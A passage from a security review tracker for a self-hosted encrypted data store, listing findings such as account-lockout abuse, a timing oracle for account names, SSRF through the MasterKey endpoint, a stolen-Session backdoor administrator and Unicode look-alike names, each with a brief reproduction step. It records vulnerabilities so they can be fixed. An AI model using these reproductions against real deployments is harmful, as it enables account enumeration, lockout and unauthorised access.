- Status: Partly (703ce1c1, 996f91e0); rest: BLACKBOX4-9. this file on 2026-12-01: fixed with gaps (no connection cap, no header-read timeout); round-2 held as documented with gaps; round-3 HTTP3-1 slow bodies fixed 996f91e0 (held round 4); round-4 BLACKBOX4-9: a trickled header keeps a connection for ever
- Scope: Backend
- Relevance: Accept: left: a trickled header keeps a connection (BLACKBOX4-9); needs a sustained outside attacker, temporary, no header deadline in Vert.x
- Where: eds-quarkus/src/main/resources/application.properties (idle/read timeouts; no connection cap, no header deadline)
- Reproduction: Open connections and send an incomplete request head a byte at a time; a head trickled a byte every 50 s was still open after 152 s.
- To close it: A header-read deadline (not possible with current Vert.x) or make the proxy templates' header timeouts and a per-address connection cap a documented requirement
- Owner decision: header read deadline not possible with current Vert.x (mitigated in proxy templates): accept?
- Re-found in round 6 (R6-HTTP-9): no connection cap; the reviewer adds that a comment in application.properties :89-97 calls an earlier stall of the HTTP layer's connection limit "not understood" (a leaked counter is speculation, nothing found to check)

### DATA-5 / R6-DATA-11: Integer identities (eds_sessions.id and all others) are 32 bit

- Severity: Info; SUSPECTED
- Status: Open. code: eds-schema.sql at feature/refactor still has 16 `INTEGER GENERATED BY DEFAULT AS IDENTITY` columns; no later round touched it
- Scope: Backend
- Relevance: Fix if cheap: unreachable for small groups, but the schema freezes at go-live: BIGINT identities in eds-schema.sql now are the cheap moment
- Where: eds-core/src/main/resources/META-INF/eds-schema.sql (INTEGER GENERATED BY DEFAULT AS IDENTITY)
- Reproduction: Each login inserts a session row; after 2^31 ids every insert of that table fails.
- To close it: BIGINT identities before go-live (the model is frozen afterwards)
- Re-found in round 6 (R6-DATA-11): more detail: `data_id INTEGER` in the parts, `circleId.intValue()` in the claims, the advisory-lock key as two ints; decide before go-live (model freeze)

### AUTH-2: With the lock enabled, anyone can lock out any account, including the System Administrator

- Severity: Medium; CONFIRMED
- Status: Open (parked fix). code: CommonDao.beginAttempt counts failures by memberId only (no source); the default-delay variant R2-AUTHZ-1 was fixed by 55baa707 (held round 3), but round-4 authz lists AUTH-2 as known open
- Scope: Backend
- Relevance: Owner decision: question: hard lock per account, per (account, source), or never for the Stone Administrator? Now: the lock is off by default (eds.auth.max.failed.attempts 0); when an administrator enables it, failures count per account and anyone can lock any account for 15 minutes
- Where: eds-core/.../model/CommonDao.java:beginAttempt, managers/AuthAttempts.java
- Reproduction: With eds.auth.max.failed.attempts=3, three wrong logins for the administrator's name make the right passphrase fail for 15 minutes; name variants share the counter.
- To close it: Lock per (account, source) or never hard-lock the Stone Administrator, and let an administrator end a lock
- Owner decision: per-source brute-force lock (many sources get more guesses; NAT neighbours lock together); 503 for the login delay refusal
- Fix reviewed on iteration/round-2: 03e009c1 (failed logins locked per source, after F3 review F3-2 found the same flaw; not reviewed again; combined tree RED)

### AUTH-3 / R5-AUTHZ-2 / R6-AUTHZ-4: Unauthenticated oracle for account names, pending invitations and Circle membership (a request with a circleId answers before the passphrase is checked)

- Severity: Medium; CONFIRMED
- Status: Open. round-4 authz re-confirmed (alice 404 in 0.05 s vs unknown 401 in 0.20 s); code: findMemberByNameAndCircleId still throws "No Trustee information found" before the passphrase is checked
- Scope: Backend
- Relevance: Fix if cheap: an outsider learns account names and Circle membership, no content; small fix: with a circleId check the passphrase first and answer a non-member with the same 401
- Where: eds-core/.../managers/AuthAttempts.java:findAccount, CommonDao.findMemberByNameAndCircleId
- Reproduction: POST /trustees/fetchTrustees {accountName:<guess>, credential:<anything>, circleId:"00000000-..."}: an existing account gets 404 in ~5 ms, an unknown name 401 after ~200 ms.
- To close it: With a circleId check the passphrase of the named account first and answer a non-member with the same 401 after the same work
- Re-found in round 5 (R5-AUTHZ-2): the same flaw, PoC authz/t11.py: with a wrong passphrase and the `circleId` of Fam, member `alice` gets 401 after 0.21 s, an existing non-member `sally` gets 404 "No Trustee information found ..." after 0.00 s, an unknown name 401 after 0.22 s; so the answer and the time tell whether an account exists and belongs to the Circle, at no PBKDF2 cost and outside the delay (`fetchCircles` with `circleId` does not leak). Fix named by the reviewer: catch the identification failure in `AuthAttempts.findAccount`, go on to `checkPassphrase`, then answer. SECURITY.md ("Open") lists it.
- Re-found in round 6 (R6-AUTHZ-4): the same flaw (`AuthAttempts.findAccount :137` answers before the passphrase when a `circleId` is given: account name and role are the oracle)

### AUTH-4 / R6-AUTHZ-9: A Session alone suffices for operations which create durable access or destroy data (createMember ADMIN, invite, alterMember, settings, Circle delete, rotation)

- Severity: Medium; CONFIRMED
- Status: Open. code: requirePassphraseFor asks the passphrase for LOGIN, INVALIDATE, RECOVER, REKEY, own DELETE and name/key UPDATE only, not CREATE (ADMIN role), INVITE, ALTER, settings or Circle delete; only the MasterKey rotation part (R2-AUTHZ-3) was fixed (4c144cec)
- Scope: Backend
- Relevance: Owner decision: question: which operations must ask the passphrase again (create ADMIN, invite, alter, settings, Circle delete)? Now: a Session suffices for them; it needs a stolen Session
- Where: ProcessMemberManager.requirePassphraseFor, ProcessCircleManager.deleteCircle, SettingManager
- Reproduction: POST /members/createMember with credentialType SESSION and memberRole ADMIN made a `backdoor` administrator who outlived the stolen Session.
- To close it: Require PASSPHRASE (or a fresh re-authentication) for createMember, inviteMember, alterMember, deleting others, settings and Circle delete; rate-limit rotations
- Re-found in round 6 (R6-AUTHZ-9): the same flaw: a stolen Session suffices for the durable operations (admin, invite, Trustee)

### AUTH-6 / R6-AUTHZ-2: A pending invitation outlives the rights of the one who issued it

- Severity: Medium; CONFIRMED
- Status: Accepted (small groups: hostile demoted Circle Administrator needed; invitations expire). code: the grant has no inviter at feature/refactor and the acceptance does not look at the inviter (invited_by exists only on iteration/round-2, for quotas); not re-reported later
- Scope: Backend
- Relevance: Accept: needs a hostile, demoted Circle Administrator; a pending invitation expires (168 h)
- Where: ProcessMemberManager.inviteMember / processInvitation, InvitationEntity
- Reproduction: B (Circle ADMIN) invites newbie with trustLevel ADMIN, A demotes B to READ, then the token is accepted: newbie becomes ADMIN of the Circle.
- To close it: Store the inviter on the grant, require it to be ADMIN at acceptance and cap the level; drop grants on demotion or removal; list and revoke pending invitations
- Re-found in round 6 (R6-AUTHZ-2): the same flaw (`processInvitation :1064-1090` checks only token, expiry and key status; no inviter column); new: the rotation start re-wraps for the Trustee which the old invitation made, so it is permanent, and the delete or invalidation of the inviter does not end it either. The reviewer rated it Medium; the row keeps its rating (a hostile, demoted Circle Administrator is needed, expiry 168 h)

### AUTH-7 / AUTH-9 / BLACKBOX4-8 / R5-AUTHZ-3: Any Member can mint accounts without the System Administrator (open registration), including accepting their own invitation

- Severity: Medium; CONFIRMED
- Status: Open (parked fix). round-4 BLACKBOX4-8 re-confirmed (100 invitations at 105/s by a STANDARD Member); no invitation quota at feature/refactor (eds.invitation.max.* only on iteration/round-2)
- Scope: Backend
- Relevance: Owner decision: question: who may invite, and how many pending invitations per chain? Now: any Circle Administrator invites without a limit; only a hostile Member abuses it
- Where: ProcessMemberManager.inviteMember, ProcessCircleManager.perform, processInvitation
- Reproduction: E creates a Circle, invites sybilN and accepts each invitation himself with the returned token; no limit.
- To close it: Decide who may invite; limit pending invitations and accounts per inviter chain and per stone
- Owner decision: invitation limits 20 pending / 10 an hour (and who may invite): defaults right?
- Fix reviewed on iteration/round-2: 58710626, 03e009c1 (F3 review F3-1: per-inviter limits grow exponentially, then counted per chain in 03e009c1; combined tree RED)
- Re-found in round 5 (R5-AUTHZ-3): the same flaw, PoC authz/t8.py: a STANDARD Member made `CarolsRoom` and sent 150 inviteMember calls in 2.7 s, all 200; fetchMembers then lists 156 accounts for everybody, the pending ones indistinguishable from real accounts (`mustChangePassphrase` false; see ACCESS-3), their names held for the 7 days of the invitation so family names can be squatted. New in the details: the suggestion to mark pending accounts in the list, or to leave them out for Members.

### AUTH-8: Dummy PBKDF2 for an unknown name uses the current iteration setting, not the account's: timing oracle for names after a change of eds.crypto.pbe.iterations

- Severity: Medium; CONFIRMED
- Status: Partly (b4007a18); rest: see details. code: the dummy takes the costliest account's cost, but accounts are not re-derived with the current iterations at login, so older cheaper accounts still answer faster than unknown names; not re-attacked later
- Scope: Backend
- Relevance: Accept: left: accounts are not re-derived with a raised iteration count, so after a change of eds.crypto.pbe.iterations an outsider can tell names by timing; names only, no content
- Where: AbstractManager.spendThePassphraseCost, CommonDao.findMemberOfHighestPasswordCost
- Reproduction: With eds.crypto.pbe.iterations raised to 5,000,000 an unknown name took 4.5 s and an older account 0.19 s.
- To close it: Re-derive with the current count on a successful login (upgrade the account)

### ACCESS-1 / R6-AUTHZ-15: Any ADMIN-role account (not only the first) can delete any Circle and any Member and change all settings; the Circle delete rule contradicts its Javadoc

- Severity: Medium; CONFIRMED
- Status: Open. code: hasAdminRights() is true for every MemberRole.ADMIN or a Circle ADMIN; not re-reported in later rounds
- Scope: Backend
- Relevance: Owner decision: question: may every ADMIN-role account delete any Circle and Member and change settings, or only the Stone Administrator? Now: every ADMIN role
- Where: ProcessCircleManager.hasAdminRights/deleteCircle, SettingManager, deleteMember
- Reproduction: A second ADMIN (adm2) calls DELETE /circles/<id> of a Circle he is not in, DELETE /members/<carol> and POST /settings: all 200.
- To close it: Decide and document; limit Circle delete to Circle administrators or the marked Stone Administrator, settings and member deletion to the Stone Administrator
- Owner decision: who may delete a Circle and change settings (any ADMIN role or the Stone Administrator only)? (report: decide and document)
- Re-found in round 6 (R6-AUTHZ-15): an observation of what the ADMIN role may do to Circles it is not in; stated in SECURITY.md

### ACCESS-2: A Circle administrator can force any existing Member into a Circle without consent and chooses that Member's Circle secret

- Severity: Medium; CONFIRMED
- Status: Accepted (small groups: hostile Circle Administrator needed; the Member can leave). code: inviteMember for an existing account still calls addToCircle(found, inviter, trustLevel, request.getSecret()) at once; not re-reported
- Scope: Backend
- Relevance: Accept: needs a hostile Circle Administrator; the Member sees the Circle and can leave it
- Where: ProcessMemberManager.inviteMember -> addToCircle
- Reproduction: POST /members/inviteMember {newAccountName:"bob", circleId:<own Circle>, secret:<attacker value>} adds bob with no step on his side.
- To close it: A pending join the Member must accept; no secret for an existing account until accepted

### ACCESS-3 / R5-AUTHZ-8: Every Member sees every account, including pending invitations, the first administrator and who must still change the passphrase

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: Members know each other; only Members see the list). code: the list branch returns every MemberEntity with firstAdministrator and mustChangePassphrase; rounds 3 and 4 authz list it as known open
- Scope: Backend
- Relevance: Accept: Members know each other; only a Member sees the list
- Where: eds-core/.../managers/FetchMemberManager.java:perform (list branch)
- Reproduction: A Member of no Circle calls GET /members and gets every account, pending invitations, firstAdministrator and mustChangePassphrase.
- To close it: Leave out pending invitations and the two flags for non-administrators; a setting to list only Members who share a Circle
- Re-found in round 5 (R5-AUTHZ-8): the same, PoC authz/t5.py: `carol` with no Circle gets every account name, role, firstAdministrator, mustChangePassphrase, avatar, publicKey and the pending accounts, while the per-Member answer hides the Circles by `eds.show.trustees`; the list doesn't hide the Members, so that setting doesn't give the isolation its name implies. Matters only if one stone runs more than one group; the reviewer suggests to document it or to filter by shared Circle.

### CRYPTO-1: The "128 bit" entropy estimator accepts natural-language and keyboard-pattern passphrases (and MasterKey secrets) of 20-45 bits

- Severity: Medium; CONFIRMED
- Status: Partly (1ef326e3, 443e12de); rest: AUTHZ4-5. floor of 15 characters and 64 bits (1ef326e3), visible symbols and keyboard walks (443e12de); round-3 BLACKBOX3-5 partly fixed; round-4 AUTHZ4-5 (with BLACKBOX4-2): one separator between symbols passes the 64-bit floor and the 128-bit MasterKey bar
- Scope: Backend
- Relevance: Fix if cheap: left: AUTHZ4-5 (separators pass the floor); fix there
- Where: eds-core/.../jce/EntropyVerifier.java (passphrase floor), Tolk's port
- Reproduction: createMember accepted "the quick brown fox jumps over the lazy dog" and "1q2w3e4r5t6y7u8i9o0p-=[];"; now "q w e r t y u i o p" passes.
- To close it: One estimate over fixed Unicode data that sees separators, counters and doubling, shared by stone and Tolk; MasterKey only from a random source
- Owner decision: passphrase estimator false refusals near the floors (2.8% of random 15-letter lowercase; 42% of random 22 alphanumerics at the 128-bit bar)
- Fix reviewed on iteration/round-2: 14d3e6b6, e6ea413c (F2 review: F2-1..F2-4 regressions/gaps, then fixed in e6ea413c; combined tree RED)

### CRYPTO-2 / R6-BBOX-16: POST /masterKey reads its source URL before any passphrase check while the stone is locked or unclaimed: blind SSRF, timing oracle, block of the unlock path

- Severity: Medium; CONFIRMED
- Status: Partly (04298471, 5e5a8106, 6a6373b8, 69da6e0b); rest: BLACKBOX4-3. locked stone reads only its configured source (5e5a8106) and installs it only after authentication (6a6373b8); round-2 misses R2-AUTHZ-6, R2-CRYPTO-5, R2-HTTP-3, R2-HTTP-4, R2-BLACKBOX-1, R2-BLACKBOX-2 held round 3; claim file source BLACKBOX3-7 fixed 69da6e0b, round-4 BLACKBOX4-3: /proc/self/environ accepted as a claimer's source
- Scope: Backend
- Relevance: Accept: left: BLACKBOX4-3, a claimer naming a pseudo file; only the operator with the claim code can do it
- Where: MasterKeyManager.perform/readSecretWhileLocked/checkPermitted, jce/MasterKey source readers
- Reproduction: POST /api/v1/masterKey {"accountName":"attacker","credential":"<b64>","url":"https://10.0.0.5:8443/"} on a locked stone: the stone connected, and the time told open, closed or blackholed.
- To close it: Refuse pseudo-filesystem and oversized source files (BLACKBOX4-3)
- Owner decision: MasterKey file sources: pseudo-filesystem/ownership refusals also for the starting source?
- Fix reviewed on iteration/round-2: 42796025 (F3 review F3-7: /dev/shm refused too; combined tree RED)
- Re-found in round 6 (R6-BBOX-16): an anonymous request makes a locked stone read its source (one read per `DEADLINE_MILLIS`, MasterKeyManager :578, :619-624): the designed behaviour of the CRYPTO-2 fix (R2-HTTP-3, Fixed); the reviewer proposes none

### CRYPTO-3: The MasterKey is not stretched and its key check value sits in the database: offline guess oracle for a weak MasterKey source

- Severity: Medium; SUSPECTED
- Status: Partly (17d1e24e); rest: AUTHZ4-5. code: the source is stretched once with 600,000 iterations (MasterKey.DEFAULT_ITERATIONS) before any subkey; a text source is still accepted when it passes the 128-bit bar, which AUTHZ4-5 defeats with separators, and BLACKBOX4-3 takes a known file (/proc/self/environ)
- Scope: Backend
- Relevance: Fix if cheap: left: weak text MasterKey sources pass through AUTHZ4-5; fix there (or refuse text sources); the scripts generate random keys
- Where: eds-core/.../jce/MasterKey.java (derive, stretch, kcv), MasterKeyManager setup
- Reproduction: Read eds_masterkey.kcv from a database copy and test candidate secrets offline (now 600,000 PBKDF2 iterations each).
- To close it: Refuse non-random MasterKey sources (at least 32 random bytes, no text)
- Fix reviewed on iteration/round-2: 14d3e6b6, e6ea413c, 42796025 (F2/F3; combined tree RED)

### CRYPTO-6 / R5-CRYPTO-5 / R5-CRYPTO-10 / R6-CRYPTO-11: Secrets are not wiped from the heap

- Severity: Info; SUSPECTED
- Status: Partly (69da6e0b); rest: see details. 69da6e0b wipes MasterKey source copies (R2-CRYPTO-10 and CRYPTO3-4 held round 4); code: the PBEKeySpec in Crypto.derivePasswordKey is still not cleared (no clearPassword), JSON strings and SecretKeySpec copies remain
- Scope: Backend
- Relevance: Fix if cheap: touches the promise only for someone reading the stone's memory; cheap part: clearPassword on the PBEKeySpec in Crypto.derivePasswordKey; the rest (JSON strings) is a documented residue
- Where: jce/Crypto.java derivePasswordKey (PBEKeySpec), jce/MasterKey, RotationBean
- Reproduction: n/a (code reading): a heap dump, core or swap page of the stone holds passphrases and keys.
- To close it: Clear the PBEKeySpec, keep long-lived keys Destroyable, document the residue
- Re-found in round 5 (R5-CRYPTO-5, R5-CRYPTO-10): R5-CRYPTO-5 counted the copies: after a few logins `jcmd <pid> GC.heap_dump -all` found a test passphrase 7 times as Base64 (the JSON text), 6 times as UTF-16 (char arrays) and 2 times as Latin-1; the PBEKeySpec is never `clearPassword()`ed and the SecretKeyFactory keeps its own copy; the copies live until the memory is reused (an earlier stone which had not logged in recently held none); fix: `spec.clearPassword()` after `generateSecret`, parse `credential` into `byte[]` without a String step where possible, say in RUNNING.md that memory access defeats the promise anyway. R5-CRYPTO-10: `CircleRotations.RUNNING` keeps the `Handoff(current, previous)` Circle Secrets for a whole rotation, `SecretEDSKey` wraps a `SecretKeySpec` which can't be destroyed, `MasterKey.Material` lives for the life of the stone (by design).
- Re-found in round 6 (R6-CRYPTO-11): `Crypto.derivePasswordKey :138-141` (the PBEKeySpec is not cleared, `getEncoded` is not wiped), `MasterKey.nextSecret :275`; the next secret stays in the heap from the start until the take-over

### CRYPTO-7 / R5-BBOX-3 / R6-CRYPTO-8 / R6-CRYPTO-15: Key derivation details deviate from common practice

- Severity: Info; SUSPECTED
- Status: Open. code: generateSecretChars still casts each byte to a char (bytes >= 0x80 become U+FF80..U+FFFF); PBKDF2-HMAC-SHA512 without normalisation; not re-reported
- Scope: Backend
- Relevance: Owner decision: question: keep PBKDF2-SHA512 over the current char conversion, or UTF-8/NFKC input (and Argon2id) before the model freeze? Now: no normalisation, bytes over 0x7F become U+FF80..U+FFFF
- Where: jce/Crypto.generateSecretChars, KeyAlgorithm.PBE_GCM_256, MasterKey.peersKey, StatusManager.checksum
- Reproduction: n/a (design reading): a passphrase with non-ASCII bytes gives a PBKDF2 input no other implementation reproduces.
- To close it: Pass UTF-8 bytes (NFKC first) to PBKDF2; plan Argon2id while the model is not frozen
- Owner decision: PBKDF2 iteration floor (the owner backlog)
- Re-found in round 5 (R5-BBOX-3): the same, as a user-visible case: PoC blackbox/uni1.json: `uni` made with the NFC passphrase `café`: login with the NFC form 200, with the NFD form (another system's keyboard) 401, and each failed attempt feeds the login delay; the recovery code is the way back. Names are NFC-normalised, passphrases are not. Whether Rune or Tolk normalise before sending was not verified. A change after go-live needs a migration for accounts whose passphrase has non-ASCII characters, so decide it before the model freeze (NFKC as NIST SP 800-63B advises, in the stone and both clients).
- Re-found in round 6 (R6-CRYPTO-8): passphrases are not Unicode-normalised and are widened per byte (`Crypto.generateSecretChars :166-173`, `(char) secret[i]`); the derived keys are stored, so decide before go-live (model freeze)
- Re-found in round 6 (R6-CRYPTO-15): a raw-bytes MasterKey source and the zero-padding equivalence of HMAC keys (a known property of PBKDF2-HMAC; note only, not re-checked)

### CRYPTO-8 / R5-CRYPTO-8: What the database shows without the MasterKey: names and exact sizes in clear

- Severity: Info; SUSPECTED
- Status: By design. this file on 2026-12-01: By design; the later name seals (1f798093, CRYPTO4-1) are integrity, not confidentiality
- Scope: Backend
- Relevance: Accept: by design: names and sizes, no content; written in SECURITY.md
- Where: eds-core/src/main/resources/META-INF/eds-schema.sql (eds_metadata.name, sizes)
- Reproduction: Read the tables of a database copy: names and exact sizes are in clear.
- To close it: State it in SECURITY.md; optional size padding
- Re-found in round 5 (R5-CRYPTO-8): read with psql from a copy: in plain text are account names, display names, avatars, public keys, roles, the Stone Administrator flag, trust levels and the whole membership graph, Circle names, every Data Object and folder name, parent ids, media types, content lengths (part lengths give the size to the byte), timestamps, failed-login counters and lock times, status key hashes; not covered by any seal: `eds_metadata` (name, parent_id, circle_id, type; TOPIC8-1), `eds_data` (key_id, checksum, sanity columns), `eds_keys` (status), `eds_trustees.previous_key_id`, `previous_circle_key`, `external_key`, `eds_masterkey` (state, salt, iterations, kcv), `eds_status_keys`, `eds_sessions`. SECURITY.md ("What the stone still sees", "What the database holds") says so; the opening sentence of the API description ("a copy of the database alone is not readable") is DOC5-4.

### CRYPTO-9 / R6-BBOX-8: Download token is a bearer secret in the URL query, valid 60 minutes by default

- Severity: Info; CONFIRMED
- Status: Partly (69da6e0b); rest: see details. tokens bound to the Session (end at its logout; round-4 CRYPTO3-2 held as designed); code: still in the URL query, eds.download.token.lifetime.minutes default 60
- Scope: Backend
- Relevance: Accept: left: the token is in the URL for up to 60 minutes; bound to the live Session, it leaks only from the Member's own device or logs
- Where: managers/MediaManager.java downloadToken/openDownloadToken, services/DataService (content?token)
- Reproduction: A token from POST /data/{id}/token opens GET /data/{id}/content?token=... for anyone holding the URL.
- To close it: A shorter default lifetime and the token kept out of request logs
- Owner decision: download tokens: session-bound variant enough, or per-token key (schema change)?
- Re-found in round 6 (R6-BBOX-8): the same: the download token in the query string lands in proxy logs; the proxy-help log hint is the open part

### INPUT-1 / R5-BBOX-4: Names are not validated or normalised (look-alikes, zero-width, bidi, NBSP, NUL, empty); Circle, object and entry names accept control and bidi characters

- Severity: Medium; CONFIRMED
- Status: Partly (b4007a18, 1d4bc290, c03b7113); rest: AUTHZ4-7, AUTHZ4-3, BLACKBOX4-6. round-2 R2-AUTHZ-7 (no-break spaces) fixed 1d4bc290; round-3 AUTHZ3-2/BLACKBOX3-2 (invisible marks) fixed c03b7113; round-4 AUTHZ4-7 (marks that render as nothing), AUTHZ4-3 (acceptance on other endpoints skips the checks), BLACKBOX4-6 (other spaces in non-account names) open
- Scope: Backend
- Relevance: Owner decision: question: the account-name rule (allow-list and skeleton, which merges i/I/l/1 and O/0)? Now: one rule over Unicode categories; the cheap parts are AUTHZ4-3, AUTHZ4-7, BLACKBOX4-6
- Where: eds-api/.../requests/AbstractRequest.java name checks, CaseFolding, ProcessMemberManager
- Reproduction: Create or invite `bоb` (Cyrillic o), `bob`+U+200B or `admin1`+NBSP next to the real names: all 200.
- To close it: One normalisation for every name, an allow-list for account names, a skeleton for unique names, applied on every endpoint
- Owner decision: account names allow-list (letters/digits, single spaces, few marks) and skeleton merging i/I/l/1, O/0
- Fix reviewed on iteration/round-2: ed39641d, d6e6f09e, 22649cb9 (F2 review F2-5..F2-7: skeleton misses and old rows; combined tree RED)
- Re-found in round 5 (R5-BBOX-4): PoC blackbox/: next to `alice` the Stone Administrator or an inviter made `аlice` (Cyrillic a), `ａlice` (full-width a), `alıce` (dotless i) and `álice` (combining accent), all 200; these are the documented look-alikes (SECURITY.md, "Accepted limits, gathered"). New: the case folding is simple, not full: `ISTANBUL` collides with `İstanbul`, but `STRASSE` does not collide with `straße`; the reviewer suggests a confusable skeleton (UTS #39) or one script plus digits, and at least full case folding. The parked skeleton would not close the ß case; decide it with the allow-list question.

### INPUT-3: Unhandled errors return raw exception text (SQL statement, NullPointerException message); a null pageSize gives a 500

- Severity: Low; CONFIRMED
- Status: Partly (703ce1c1, 6a6373b8, 4afcf2c6); rest: HTTP4-7. round-2 partly broken for crypto errors, R2-CRYPTO-8 (fixed 6a6373b8, held round 3); round-3 DATA3-2 fixed 4afcf2c6; round-4 BLACKBOX4-10: malformed JSON and bad query parameters get raw 400/404/415 without an EDS body (with HTTP4-7)
- Scope: Backend
- Relevance: Fix if cheap: left: HTTP4-7, contract answers for failures before the endpoint
- Where: services/CommonService.java runRequest, FailureMapper
- Reproduction: POST /settings with a 1,000,000-character key returned the SQL statement; fetchData with pageSize null answered 500.
- To close it: EDS answers for failures before the endpoint (JSON parse, parameters) through exception mappers
- Fix reviewed on iteration/round-2: 78d4315d (EDS answers for the HTTP layer; F1; combined tree RED)

### INPUT-4 / R6-AUTHZ-8: Circle names are an existence oracle across the stone

- Severity: Low; CONFIRMED
- Status: Open. code: "A Circle with the requested name already exists." is still answered across the stone; not re-reported
- Scope: Backend
- Relevance: Owner decision: question: keep stone-wide unique Circle names (a Member learns that a name exists)? Now: unique stone-wide
- Where: eds-core/.../managers/ProcessCircleManager.java (name conflict on create and rename)
- Reproduction: POST /circles or PUT /circles/{id} with a guessed name tells whether a Circle of that name exists anywhere on the stone.
- To close it: Scope uniqueness to the creator, or accept it as documented; rate-limit both operations
- Owner decision: accept stone-wide unique Circle names (existence oracle)? (report: or accept the documented open item)
- Re-found in round 6 (R6-AUTHZ-8): the same flaw: any Member can ask whether a Circle name exists

### INPUT-6: A Member's `publicKey` is stored unvalidated

- Severity: Low; CONFIRMED
- Status: Partly (b4007a18); rest: AUTHZ4-3. pattern and length checked (b4007a18), not parsed as a key; round-4 AUTHZ4-3: acceptance of an invitation on endpoints other than updateMember skips the field checks (unchecked public keys)
- Scope: Backend
- Relevance: Fix if cheap: left: AUTHZ4-3; fix there
- Where: ProcessMemberManager setMemberKey, Constants.PUBLIC_KEY_PATTERN
- Reproduction: updateMember {publicKey:"junk"} was stored.
- To close it: One check of every Member field on every endpoint that sets it (AUTHZ4-3)
- Fix reviewed on iteration/round-2: ed39641d (one check of every Member field; F2; combined tree RED)

### INPUT-7: Documented rule "the new account name is not `admin`" is not implemented

- Severity: Low; CONFIRMED
- Status: Partly (b4007a18, 5d3f5cd1); rest: BLACKBOX4-7. round-2 held by reading; round-3 AUTHZ3-6 (reserved only at rename) fixed 5d3f5cd1, held round 4; round-4 BLACKBOX4-7: look-alikes of `admin` (Cyrillic, fullwidth) are taken, also by invitation
- Scope: Backend
- Relevance: Owner decision: left: BLACKBOX4-7; question: keep the reservation of admin (with look-alikes) or drop it?
- Where: ProcessMemberManager.updateOwnAccountName, RESERVED_ACCOUNT_NAME
- Reproduction: updateMember with passphrase credentials and newAccountName "admin" was accepted.
- To close it: Compare the reserved name by skeleton (BLACKBOX4-7), or drop the reservation
- Owner decision: `admin` reserved for the Stone Administrator (look-alike skeleton): keep, or drop the reservation?
- Fix reviewed on iteration/round-2: d6e6f09e, ed39641d (F2; combined tree RED)

### INPUT-8: Display names can copy another Member's name

- Severity: Info; CONFIRMED
- Status: By design. owner decision recorded in this file and the display-name decision: not unique, never empty, plain text, "(username)" only in the room member view
- Scope: Backend
- Relevance: Accept: by owner decision (display names not unique)
- Where: ProcessMemberManager.applyDisplayName, AbstractRequest.checkValidDisplayName
- Reproduction: updateMember with displayName "alice" or "System Administrator" is accepted.
- To close it: - (by decision)

### INPUT-10 / R2-HTTP-9 / R5-HTTP-10 / R6-BBOX-12: Unauthenticated disclosure of version, database engine, persistence and storage ceiling; full OpenAPI document exposed

- Severity: Info; CONFIRMED
- Status: Open. round-2 R2-HTTP-9 re-reported it as an owner question; round 3 not re-reported (owner question)
- Scope: Backend
- Relevance: Owner decision: question: answer version, database kind and storage ceiling to anonymous callers, and publish the OpenAPI document? Now: answered to anybody
- Where: POST /api/v1/version (VersionService), GET /api/v1/openapi.json
- Reproduction: curl -XPOST -H 'content-type: application/json' -d '{}' <stone>/api/v1/version returns version, database kind, persistence and storage ceiling.
- To close it: Drop database/persistent/storageCeiling for anonymous callers, or accept for clients
- Owner decision: anonymous POST /version information (version, database kind, storage ceiling)
- Re-found in round 5 (R5-HTTP-10): `POST /version` with `{}` answers version, database, persistent and storageCeiling (`persistent:false` on a test stone) without a credential. New: the management port answers the health detail (database product, test-stone note, driver error text including the host and port of the database, e.g. "Connection to 127.0.0.1:19135 refused") to anyone who can reach it; it is bound to 127.0.0.1 by default and not published by `stone`, but the container image binds 0.0.0.0 inside; the Host header is not checked, so a page in a browser on the same host could read it after DNS rebinding. Cheap part: on the management port show only UP/DOWN of `/q/health/ready` without driver messages.
- Re-found in round 6 (R6-BBOX-12): the same: `POST /version` answers to anybody

### INPUT-12 / R5-FEAT-9 / R5-BBOX-9: Assorted API behaviour which differs from the documentation

- Severity: Info; CONFIRMED
- Status: Open. Not verified in detail: (a) the invalidate text now says the caller's own credentials (MemberService); (b)-(g) not checked one by one; no later round re-reported
- Scope: Backend
- Relevance: Fix if cheap: contract texts: align them and refuse an entry kind change; the disable-account question (b) stays with the owner
- Where: MemberService invalidate, ProcessMemberManager, entry update, OpenAPI texts
- Reproduction: POST /members/invalidate ignored memberId and invalidated the caller; a kind change on PUT .../entries/{id} was ignored with a success message.
- To close it: Align the OpenAPI texts, refuse an entry kind change, decide (b) with a disable-account state
- Owner decision: (b) the last Trustee of a Circle cannot be deleted: a disable-account state?
- Re-found in round 5 (R5-FEAT-9, R5-BBOX-9): R5-FEAT-9 (small inconsistencies, PoC features/): (a) `eds.data.max.inline.size=1` with `eds.data.max.total.size=5` is accepted (inline above total, a total below the use: every write then answers INSUFFICIENT_STORAGE; SettingManager.checkAllowedValues, cross-field); (b) an entry name in use answers 404 IDENTIFICATION_WARNING instead of a conflict (see DOC5-6); (c) name uniqueness is case-insensitive but the `name` prefix filter of the entry list is case-sensitive; (d) adding an entry has no idempotency key, so a retry after a lost answer adds a chat message twice; (e) removing a plan removes the others' items, expenses and payments whose own rules say "author only" (documented); (f) entry positions start at 1 again when a feature is removed and switched on again, so an old `after` cursor is wrong. R5-BBOX-9: `POST /members/updateMember` with a foreign `memberId` updates the caller (alice's display name changed, bob's did not; `PUT /members/{memberId}` is the other route and answers 406 for the missing role); suggested: answer 406 or 403 when `memberId` is given and is not the caller's. Fixes as each point says; (a) refuse a total below the stored size or below the inline size.

### PEER-2: A database user can hold the advisory locks of the claims and so stop all rotations (and the sanity check) on all stones

- Severity: Medium; CONFIRMED
- Status: Partly (2656fff0); rest: DATA4-6. a claim held too long is counted and told with its holder (2656fff0, the suggested warning; the hold still stops the work); round-4 DATA4-6: ClaimWatch never forgets a refused claim, after 1000 a new hold is not watched
- Scope: Backend
- Relevance: Fix if cheap: left: DATA4-6 (ClaimWatch forgets nothing); the hold itself needs database access and only stops work, it is a documented limit
- Where: peers/PostgresClaims.java, rotation/CircleRotations.java, peers/ClaimWatch.java
- Reproduction: select pg_advisory_lock(1162105682, <circle internal id>) in any database session; rotateCircle on that Circle then never runs while it is held.
- To close it: Let ClaimWatch forget old claims (DATA4-6); consider a lock key space derived from the MasterKey or a lease row
- Fix reviewed on iteration/round-2: 8d034fb8 (F3; combined tree RED)

### WEB-1: Decrypted staged files and paused downloads are not removed when the session ends by itself (expiry, 401, closed tab), only at an explicit logout

- Severity: Medium; SUSPECTED
- Status: Open. code: sessionEnded() still only clears the session and fires eds-logout (forgetDownloads only in logout()); rounds 2 and 3 rune: still as described
- Scope: Rune
- Relevance: Fix if cheap: decrypted files stay on the Member's own device after a session ends by itself; run forgetDownloads in sessionEnded()
- Where: eds-quarkus/src/main/webui/src/session.ts sessionEnded, downloads.ts
